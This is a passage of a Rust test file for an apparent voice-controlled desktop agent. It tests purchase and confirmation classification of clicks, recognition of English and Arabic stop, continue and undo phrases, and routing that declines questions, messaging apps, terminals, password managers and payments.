    assert_eq!(d(&l), BUYS);
    assert!(!text(&l).contains("Details"));
}
#[test]
fn a_click_at_a_point_is_a_whole_click() {
    // By its own way it is only chosen, and nothing more. A click can do more than that.
    let does_it = |t: Thing, w: Does| does(Do::Point { x: 20, y: 20, what: "it".into() }, &drawn(vec![at((0, 0, 50, 50), 0, Thing { does: w, ..t })]));
    for w in [Does::Selects, Does::Opens] {
        assert_eq!(does_it(thing(Kind::ListItem, "Delete all"), w), does_it(thing(Kind::ListItem, "Delete all"), Does::Unknown), "{w:?}");
        assert_eq!(does_it(thing(Kind::ListItem, "Pay now"), w), BUYS, "{w:?}");
        assert_eq!(does_it(thing(Kind::Tab, "Details"), w), UNSURE, "never without asking");
    }
}
#[test]
fn what_has_no_name_counts_at_a_point() {
    let item = at((0, 0, 60, 60), 0, thing(Kind::ListItem, "Milk"));
    let see = |o: Thing| {
        let l = Look { others: vec![o], ..drawn(vec![item.clone()]) };
        shown(&Do::Point { x: 20, y: 20, what: "Milk".into() }, UNSURE, &l, |n| n.checked_sub(1)).unwrap().text
    };
    let cross = see(at((10, 10, 30, 30), 0, thing(Kind::Text, "")));
    assert!(cross.starts_with("Click something without a name") && !cross.contains("(list item)"), "{cross}");
    let picture = see(at((10, 10, 30, 30), 0, thing(Kind::Image, "Remove")));
    assert!(picture.starts_with("Click \u{201c}Remove\u{201d} (image)"), "{picture}");
    let l = Look { others: vec![at((10, 10, 30, 30), 0, thing(Kind::Image, "Pay now"))], ..drawn(vec![item.clone()]) };
    assert_eq!(does(Do::Point { x: 20, y: 20, what: "Milk".into() }, &l), BUYS);
}

#[test]
fn what_he_says_while_it_works() {
    for (said, w) in [
        ("stop", Word::Stop), ("Stop!", Word::Stop), ("stop stop stop", Word::Stop), ("please stop it now", Word::Stop), ("cancel that", Word::Stop), ("never mind", Word::Stop), ("وقف", Word::Stop), ("خلاص وقف", Word::Stop), ("اقف لو سمحت", Word::Stop), ("كفاية", Word::Stop), ("الغي", Word::Stop),
        ("go on", Word::GoOn), ("continue please", Word::GoOn), ("keep going", Word::GoOn), ("كمل", Word::GoOn), ("كمّل", Word::GoOn), ("استمر", Word::GoOn),
        ("no", Word::No), ("no thanks", Word::No), ("don't", Word::No), ("لا", Word::No), ("لأ", Word::No),
        ("what did you just do?", Word::What), ("what have you done", Word::What), ("انت عملت ايه", Word::What), ("عملت إيه دلوقتي", Word::What),
        ("do that again", Word::Again), ("Do it again, please", Word::Again), ("اعملها تاني", Word::Again), ("اعمل كده تاني", Word::Again),
    ] {
        assert_eq!(word(said), Some(w), "{said}");
    }
    // These are about something else, or say more than that.
    for said in ["stop the timer", "stop the music", "don't stop", "go on youtube", "again and again by status quo", "what did you do yesterday", "yes", "", "now", "please", "no wait press the other one", "وقف المؤقت", "لا تقف"] {
        assert_eq!(word(said), None, "{said}");
    }
}

// What gets here at all.

#[test]
fn what_is_worked_on_and_what_is_not() {
    for (said, app) in [
        ("in Notepad write a shopping list and save it on the desktop", "Notepad"),
        ("open Notepad and write a shopping list", "Notepad"),
        ("open Settings and turn on night light", "Settings"),
        ("in Excel make column B bold", "Excel"),
        ("can you make column B bold in Excel", "Excel"),
        ("go to my GitHub and open the newest release", "GitHub"),
        ("open the calculator and work out 15 percent of 4200", "Calculator"),
        ("write hello in notepad", "Notepad"),
        ("press the blue button", ""),
        ("copy the text about Facebook from my notes into Word", "Word"),
        ("close the second tab in Chrome", "Chrome"),
        ("what does this page say about returns", ""),
        ("make a new folder on the desktop called photos", "File Explorer"),
        ("افتح الآلة الحاسبة واحسب 15 في المية من 4200", "Calculator"),
        ("اكتب في النوتباد لبن وعيش وبيض", "Notepad"),
        ("افتح الاكسل وخلي العمود التاني بولد", "Excel"),
        ("دوس على حفظ", ""),
    ] {
        assert_eq!(not_for_it(said, app), None, "{said}");
    }
    for (said, app, why) in [
        ("what is Excel", "Excel", Not::Asks),
        ("how do I make a table in Excel", "Excel", Not::Asks),
        ("ازاي اعمل جدول في الاكسل", "Excel", Not::Asks),
        ("الاكسل بيعمل ايه", "Excel", Not::Asks),
        ("volume 30", "Settings", Not::Bar),
        ("play hello by adele", "Spotify", Not::Bar),
        ("pause", "Spotify", Not::Bar),
        ("set a timer for ten minutes", "Clock", Not::Bar),
        ("remind me at five to call dad", "", Not::Bar),
        ("close Excel", "Excel", Not::Bar),
        ("open Steam", "Steam", Not::Bar),
        ("وطي الصوت", "Settings", Not::Bar),
        ("send Pippa a WhatsApp saying I am late", "Google Chrome", Not::Own(Own::Messenger)),
        ("ابعت واتساب لعمر قوله انا جاي", "Google Chrome", Not::Own(Own::Messenger)),
        ("reply to the last one on Facebook with thanks", "Google Chrome", Not::Own(Own::Messenger)),
        ("write hello to Pippa", "WhatsApp", Not::Own(Own::Messenger)),
        ("like the last photo", "Instagram", Not::Own(Own::Messenger)),
        ("write a post", "Facebook", Not::Own(Own::Messenger)),
        ("write a comment", "تيك توك", Not::Own(Own::Messenger)),
        ("type dir", "Windows Terminal", Not::Own(Own::Closed)),
        ("write hello", "Claude", Not::Own(Own::Closed)),
        ("copy my login", "Bitwarden", Not::Own(Own::Closed)),
        ("send 5 dollars", "PayPal", Not::Own(Own::Buys)),
    ] {
        assert_eq!(not_for_it(said, app), Some(why), "{said}");
    }
}
